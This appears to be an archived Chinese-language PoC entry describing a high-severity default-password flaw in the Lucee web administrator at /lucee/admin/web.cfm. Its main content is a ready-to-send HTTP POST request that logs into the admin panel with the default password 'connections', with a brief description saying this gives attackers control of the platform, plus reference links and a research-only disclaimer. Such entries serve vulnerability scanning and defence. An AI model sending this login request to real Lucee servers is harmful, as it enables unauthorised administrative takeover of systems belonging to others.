---
title: Lucee /lucee/admin/web.cfm 默认口令漏洞
cve: ''
severity: 高危
type: 默认口令
vendor: ''
product: Lucee
published: '2026-03-09'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/QTT5Kyo_BbzeqxWeP5oDkhTRa-Wz1pk7hw3-fXB3GsiqFQd92KzE-A2XAVfU4UacfDapa3ZNMcn2DRbqqQACwTV5EQw
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/lucee/lucee-default-login.yaml
- https://support.intranetconnections.com/hc/en-us/articles/115012060627-Lucee-Configuration
- https://rorylaitila.gitbooks.io/lucee/content/resetting_admin_password.html
- https://www.sprocketsecurity.com/blog/building-lucee-extensions-for-remote-code-execution
- https://vulners.com/nessus/WEB_APPLICATION_SCANNING_115028
- https://dev.lucee.org/t/after-lucee-restart-all-lucee-web-contexts-use-server-admin-password/14720
- https://docs.lucee.org/recipes/admin-password.html
- https://kb.viviotech.net/display/KB/Accessing+Your+Lucee+Web+Context+in+Your+Shared+Lucee+Hosting+Account
- https://www.ephost.com/account/index.php/knowledgebase/491/Getting-Started-Lucee-ColdFusion.html
---

# Lucee /lucee/admin/web.cfm 默认口令漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QTT5Kyo_BbzeqxWeP5oDkhTRa-Wz1pk7hw3-fXB3GsiqFQd92KzE-A2XAVfU4UacfDapa3ZNMcn2DRbqqQACwTV5EQw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：默认口令
- **影响产品**：Lucee
- **收录日期**：2026-03-09
- **PoC 状态**：Public

## 描述

Lucee凭借对Java集成、HTTP、ORM和动态脚本的支持，被开发者广泛用于构建可扩展的高速应用程序。攻击者可通过默认口令漏洞控制整个平台，使用管理员权限操作核心的功能。其存在默认管理账户口令connections。

## PoC

```http
POST /lucee/admin/web.cfm HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/34.0.1847.137 Safari/4E423F
Connection: close
Content-Length: 64
Content-Type: application/x-www-form-urlencoded
Accept-Encoding: gzip

login_passwordweb=connections&lang=en&rememberMe=s&submit=submit
```

独立文件：[`pocs/2026/2026_lucee-lucee-admin-web-cfm-默认口令漏洞.http`](../../pocs/2026/2026_lucee-lucee-admin-web-cfm-默认口令漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/lucee/lucee-default-login.yaml
- https://support.intranetconnections.com/hc/en-us/articles/115012060627-Lucee-Configuration
- https://rorylaitila.gitbooks.io/lucee/content/resetting_admin_password.html
- https://www.sprocketsecurity.com/blog/building-lucee-extensions-for-remote-code-execution
- https://vulners.com/nessus/WEB_APPLICATION_SCANNING_115028
- https://dev.lucee.org/t/after-lucee-restart-all-lucee-web-contexts-use-server-admin-password/14720
- https://docs.lucee.org/recipes/admin-password.html
- https://kb.viviotech.net/display/KB/Accessing+Your+Lucee+Web+Context+in+Your+Shared+Lucee+Hosting+Account
- https://www.ephost.com/account/index.php/knowledgebase/491/Getting-Started-Lucee-ColdFusion.html
